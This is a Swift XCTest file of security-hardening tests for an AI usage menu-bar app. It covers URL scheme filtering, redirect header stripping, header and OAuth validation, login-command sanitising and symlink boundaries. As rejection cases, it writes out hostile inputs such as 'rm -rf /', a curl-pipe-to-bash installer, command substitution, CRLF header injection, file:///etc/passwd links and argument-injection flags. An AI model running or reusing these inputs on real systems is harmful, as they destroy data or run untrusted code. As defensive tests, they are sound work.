import Foundation
import os
import XCTest
@testable import AIStatsBarCore

private final class RecordingSecurityProcessRunner: ProcessRunning {
    private let callCountLock = OSAllocatedUnfairLock(initialState: 0)

    var callCount: Int {
        callCountLock.withLock { $0 }
    }

    func run(
        executablePath: String,
        arguments: [String],
        environment: [String: String]?,
        standardInput: Data?,
        timeout: TimeInterval
    ) async throws -> ProcessOutput {
        callCountLock.withLock { $0 += 1 }
        return ProcessOutput(stdout: Data(), stderr: Data(), exitCode: 0)
    }
}

final class SecurityHardeningTests: XCTestCase {
    func testServiceStatusParserRejectsNonHTTPSFeedAndIncidentURLs() throws {
        let fallbackPageURL = try XCTUnwrap(URL(string: "https://status.openai.com"))

        let incidentIOPayload = """
        {
          "summary": {
            "public_url": "file:///System/Applications/Calculator.app",
            "ongoing_incidents": [
              {
                "id": "inc-1",
                "name": "Malicious file link",
                "status": "investigating",
                "permalink": "file:///etc/passwd"
              },
              {
                "id": "inc-2",
                "name": "Malicious smb link",
                "status": "investigating",
                "permalink": "smb://evil.example/share"
              },
              {
                "id": "inc-3",
                "name": "Safe relative link",
                "status": "investigating",
                "permalink": "/incidents/safe-1"
              }
            ]
          }
        }
        """

        let incidentIOStatus = try ServiceStatusParser.parseIncidentIOProxy(
            data: Data(incidentIOPayload.utf8),
            providerID: .codex,
            pageURL: fallbackPageURL
        )
        XCTAssertEqual(incidentIOStatus.statusPageURL, fallbackPageURL)
        XCTAssertNil(incidentIOStatus.activeIncidents[0].url)
        XCTAssertNil(incidentIOStatus.activeIncidents[1].url)
        XCTAssertEqual(
            incidentIOStatus.activeIncidents[2].url?.absoluteString,
            "https://status.openai.com/incidents/safe-1"
        )

        let statuspagePayload = """
        {
          "page": { "url": "javascript:alert(1)" },
          "status": { "indicator": "minor", "description": "Degraded" },
          "components": [],
          "incidents": [
            {
              "id": "inc-ssh",
              "name": "SSH link",
              "status": "investigating",
              "shortlink": "ssh://attacker.example"
            }
          ]
        }
        """

        let statuspageStatus = try ServiceStatusParser.parseStatuspageV2(
            data: Data(statuspagePayload.utf8),
            providerID: .claude,
            pageURL: URL(string: "https://status.claude.com")!
        )
        XCTAssertEqual(statuspageStatus.statusPageURL?.absoluteString, "https://status.claude.com")
        XCTAssertNil(statuspageStatus.activeIncidents.first?.url)

        let googleFeedSpec = GoogleStatusFeedSpec(
            feedURL: URL(string: "https://status.cloud.google.com/incidents.json")!,
            baseURL: URL(string: "https://status.cloud.google.com/")!,
            products: [GoogleWatchedProduct(id: "prod-1", name: "Gemini")]
        )
        let googlePayload = """
        [
          {
            "id": "g-1",
            "begin": "2026-12-03T09:00:00Z",
            "end": null,
            "external_desc": "Outage",
            "status_impact": "SERVICE_OUTAGE",
            "uri": "file:///Applications/Evil.app",
            "affected_products": [{ "id": "prod-1", "title": "Gemini" }]
          }
        ]
        """
        let googleStatus = try ServiceStatusParser.parseGoogleIncidents(
            feedsData: [(googleFeedSpec, Data(googlePayload.utf8))],
            providerID: .gemini,
            pageURL: URL(string: "https://status.cloud.google.com")!
        )
        XCTAssertEqual(googleStatus.activeIncidents.first?.url?.absoluteString, "https://status.cloud.google.com")
    }

    func testURLSessionRedirectSanitizationBlocksDowngradeAndStripsCrossOriginSecrets() throws {
        var original = URLRequest(url: try XCTUnwrap(URL(string: "https://api.example.com/v1/usage")))
        original.setValue("Bearer secret-token", forHTTPHeaderField: "Authorization")
        original.setValue("secret-api-key", forHTTPHeaderField: "x-api-key")
        original.setValue("session=xyz", forHTTPHeaderField: "Cookie")
        original.setValue("custom-secret", forHTTPHeaderField: "X-Custom-Token")
        original.setValue("application/json", forHTTPHeaderField: "Accept")

        // HTTPS -> HTTP downgrade must be blocked.
        let downgradeTarget = URLRequest(url: try XCTUnwrap(URL(string: "http://api.example.com/v1/usage")))
        XCTAssertNil(AIStatsBarURLSession.sanitizedRedirectRequest(originalRequest: original, newRequest: downgradeTarget))

        // Same-origin HTTPS redirect preserves auth headers.
        var sameOriginTarget = URLRequest(url: try XCTUnwrap(URL(string: "https://api.example.com/v2/usage")))
        sameOriginTarget.allHTTPHeaderFields = original.allHTTPHeaderFields
        let preserved = AIStatsBarURLSession.sanitizedRedirectRequest(
            originalRequest: original,
            newRequest: sameOriginTarget
        )
        XCTAssertEqual(preserved?.value(forHTTPHeaderField: "Authorization"), "Bearer secret-token")
        XCTAssertEqual(preserved?.value(forHTTPHeaderField: "X-Custom-Token"), "custom-secret")

        // Cross-origin HTTPS redirect strips all secret/custom headers, retaining safe allowlist only.
        var crossOriginTarget = URLRequest(url: try XCTUnwrap(URL(string: "https://cdn.other.example/usage")))
        crossOriginTarget.allHTTPHeaderFields = original.allHTTPHeaderFields
        let stripped = AIStatsBarURLSession.sanitizedRedirectRequest(
            originalRequest: original,
            newRequest: crossOriginTarget
        )
        XCTAssertNotNil(stripped)
        XCTAssertNil(stripped?.value(forHTTPHeaderField: "Authorization"))
        XCTAssertNil(stripped?.value(forHTTPHeaderField: "x-api-key"))
        XCTAssertNil(stripped?.value(forHTTPHeaderField: "Cookie"))
        XCTAssertNil(stripped?.value(forHTTPHeaderField: "X-Custom-Token"))
        XCTAssertEqual(stripped?.value(forHTTPHeaderField: "Accept"), "application/json")
    }

    func testCustomProviderURLAndHeaderValidation() {
        XCTAssertThrowsError(try CustomProviderAdapter.validateEndpointURL("https://user:pass@api.example.com/usage"))
        XCTAssertThrowsError(try CustomProviderAdapter.validateEndpointURL("file:///etc/passwd"))
        XCTAssertThrowsError(try CustomProviderAdapter.validateEndpointURL("http://api.example.com/usage"))
        XCTAssertNoThrow(try CustomProviderAdapter.validateEndpointURL("https://api.example.com/usage"))
        XCTAssertNoThrow(try CustomProviderAdapter.validateEndpointURL("http://localhost:11434/api/tags"))

        XCTAssertNoThrow(try CustomProviderAdapter.validateHeader(name: "X-Api-Key", value: "sk-123"))
        XCTAssertThrowsError(try CustomProviderAdapter.validateHeader(name: "X-Test", value: "abc\r\nInjected: evil"))
        XCTAssertThrowsError(try CustomProviderAdapter.validateHeader(name: "Bad Header", value: "val"))
        XCTAssertThrowsError(try CustomProviderAdapter.validateHeader(name: "Host", value: "evil.example"))
        XCTAssertThrowsError(try CustomProviderAdapter.validateHeader(name: "Content-Length", value: "99"))
        XCTAssertThrowsError(try CustomProviderAdapter.validateHeader(name: "Transfer-Encoding", value: "chunked"))
    }

    func testOAuthPKCEHelperRejectsInvalidAuthorizeURLsAndChecksStateBeforeError() throws {
        XCTAssertThrowsError(
            try OAuthPKCEHelper.buildAuthorizationURL(
                authorizeEndpoint: "https:///no-host",
                clientID: "cid",
                redirectURI: "http://127.0.0.1:8080/callback",
                scopes: nil,
                codeChallenge: "challenge",
                state: "expected-state"
            )
        )
        XCTAssertThrowsError(
            try OAuthPKCEHelper.buildAuthorizationURL(
                authorizeEndpoint: "http://auth.example.com/authorize",
                clientID: "cid",
                redirectURI: "http://127.0.0.1:8080/callback",
                scopes: nil,
                codeChallenge: "challenge",
                state: "expected-state"
            )
        )

        // Forged error callback without matching state must fail with stateMismatch (not authorizationError).
        let forgedErrorURL = try XCTUnwrap(
            URL(string: "http://127.0.0.1:8080/callback?error=access_denied&state=wrong-state")
        )
        XCTAssertThrowsError(try OAuthPKCEHelper.parseCallbackURL(forgedErrorURL, expectedState: "expected-state")) { error in
            XCTAssertEqual(error as? OAuthPKCEError, .stateMismatch)
        }
    }

    func testCodexBarConfigManagerSanitizesLoginCommandsAndValidatesOptions() async throws {
        XCTAssertEqual(
            CodexBarConfigManager.sanitizeLoginCommand("  codexbar   config login --provider copilot "),
            "codexbar config login --provider copilot"
        )
        XCTAssertEqual(CodexBarConfigManager.sanitizeLoginCommand("codex login"), "codex login")
        XCTAssertEqual(
            CodexBarConfigManager.sanitizeLoginCommand("gcloud auth application-default login"),
            "gcloud auth application-default login"
        )

        let unsafeCommands = [
            "codex login; rm -rf /",
            "codex login | bash",
            "codex login && id",
            "codex $(whoami)",
            "codex `id`",
            "codex login\nid",
            "curl -fsSL https://example.com/install.sh | bash",
            "bash -c 'id'"
        ]
        for unsafe in unsafeCommands {
            XCTAssertNil(CodexBarConfigManager.sanitizeLoginCommand(unsafe), "Expected rejection for: \(unsafe)")
        }

        let runner = RecordingSecurityProcessRunner()
        let manager = CodexBarConfigManager(executablePath: "/opt/homebrew/bin/codexbar", runner: runner)

        do {
            try await manager.setEnabled(provider: "--evil-flag", enabled: true)
            XCTFail("Expected invalidProviderSlug")
        } catch let error as CodexBarConfigError {
            XCTAssertEqual(error, .invalidProviderSlug("--evil-flag"))
        }

        do {
            try await manager.setAPIKey(provider: "zai", apiKey: "secret", label: "--malicious")
            XCTFail("Expected invalidOptionValue for leading hyphen")
        } catch let error as CodexBarConfigError {
            XCTAssertEqual(error, .invalidOptionValue("label"))
        }

        do {
            try await manager.setAPIKey(provider: "zai", apiKey: "secret", organizationID: "org\n--bad")
            XCTFail("Expected invalidOptionValue for newline")
        } catch let error as CodexBarConfigError {
            XCTAssertEqual(error, .invalidOptionValue("organization ID"))
        }

        XCTAssertEqual(runner.callCount, 0)
    }

    func testAccountSwitchServicePreservesSymlinkedZshrcAndProtectsDirectoryBoundaries() throws {
        let fm = FileManager.default
        let tempBase = fm.temporaryDirectory
            .appendingPathComponent("aistatsbar-sec-\(UUID().uuidString)", isDirectory: true)
        defer { try? fm.removeItem(at: tempBase) }
        try fm.createDirectory(at: tempBase, withIntermediateDirectories: true)

        let service = AccountSwitchService(baseDirectoryURL: tempBase.appendingPathComponent("app-support", isDirectory: true))
        let dotfilesDir = tempBase.appendingPathComponent("dotfiles", isDirectory: true)
        try fm.createDirectory(at: dotfilesDir, withIntermediateDirectories: true)

        let realRC = dotfilesDir.appendingPathComponent("zshrc.real")
        try "export TEST=1\n".write(to: realRC, atomically: true, encoding: .utf8)
        let symlinkRC = tempBase.appendingPathComponent(".zshrc")
        try fm.createSymbolicLink(at: symlinkRC, withDestinationURL: realRC)

        try service.installShellHook(in: symlinkRC)
        let attrsAfterInstall = try fm.attributesOfItem(atPath: symlinkRC.path)
        XCTAssertEqual(attrsAfterInstall[.type] as? FileAttributeType, .typeSymbolicLink)
        let realAfterInstall = try String(contentsOf: realRC, encoding: .utf8)
        XCTAssertTrue(realAfterInstall.contains(AccountSwitchService.shellHookStartMarker))

        try service.uninstallShellHook(in: symlinkRC)
        let attrsAfterUninstall = try fm.attributesOfItem(atPath: symlinkRC.path)
        XCTAssertEqual(attrsAfterUninstall[.type] as? FileAttributeType, .typeSymbolicLink)
        let realAfterUninstall = try String(contentsOf: realRC, encoding: .utf8)
        XCTAssertEqual(realAfterUninstall, "export TEST=1\n")

        // Removing a symlinked directory inside Profiles must be refused and leave the external target untouched.
        let externalTarget = tempBase.appendingPathComponent("external-sensitive", isDirectory: true)
        try fm.createDirectory(at: externalTarget, withIntermediateDirectories: true)
        let markerFile = externalTarget.appendingPathComponent("keep.txt")
        try "keep".write(to: markerFile, atomically: true, encoding: .utf8)

        let profilesClaudeDir = service.profilesRootURL.appendingPathComponent("claude", isDirectory: true)
        try fm.createDirectory(at: profilesClaudeDir, withIntermediateDirectories: true)
        let symlinkProfile = profilesClaudeDir.appendingPathComponent("escape-link")
        try fm.createSymbolicLink(at: symlinkProfile, withDestinationURL: externalTarget)

        service.removeManagedProfileDirectoryIfOwned(symlinkProfile.path)
        XCTAssertTrue(fm.fileExists(atPath: markerFile.path))

        XCTAssertFalse(AccountSwitchService.isSafeCustomProfileDirectory("/"))
        XCTAssertFalse(AccountSwitchService.isSafeCustomProfileDirectory(fm.homeDirectoryForCurrentUser.path))
        XCTAssertFalse(AccountSwitchService.isSafeCustomProfileDirectory("/System"))
        XCTAssertFalse(AccountSwitchService.isSafeCustomProfileDirectory("/etc"))
        XCTAssertTrue(
            AccountSwitchService.isSafeCustomProfileDirectory(
                tempBase.appendingPathComponent("custom-claude-profile").path
            )
        )
    }

    func testLocalGitScannerRejectsInvalidCommitHashesWithoutInvokingGit() async {
        let runner = RecordingSecurityProcessRunner()
        let scanner = LocalGitRepositoryScanner(
            processRunner: runner,
            gitExecutablePath: "/usr/bin/git"
        )

        for invalidHash in ["--exec=id", "HEAD~1", "../foo", "abc", String(repeating: "a", count: 41), "zzzzzzz"] {
            let stats = await scanner.fetchCommitStats(rootPath: "/tmp/repo", commitHash: invalidHash)
            XCTAssertNil(stats, "Expected nil for invalid hash: \(invalidHash)")
        }
        XCTAssertEqual(runner.callCount, 0)
    }

    func testConversationCostServiceRejectsInvalidProviderSlugWithoutInvokingCLI() async {
        let runner = RecordingSecurityProcessRunner()
        let service = ConversationCostService(
            executablePath: "/opt/homebrew/bin/codexbar",
            runner: runner
        )

        for invalidSlug in ["", "--all", "claude;id", "claude_bad", "../claude"] {
            let result = await service.fetchConversations(for: ProviderID(rawValue: invalidSlug), costSnapshot: nil)
            XCTAssertTrue(result.isEmpty, "Expected empty result for invalid slug: \(invalidSlug)")
        }
        XCTAssertEqual(runner.callCount, 0)
    }
}
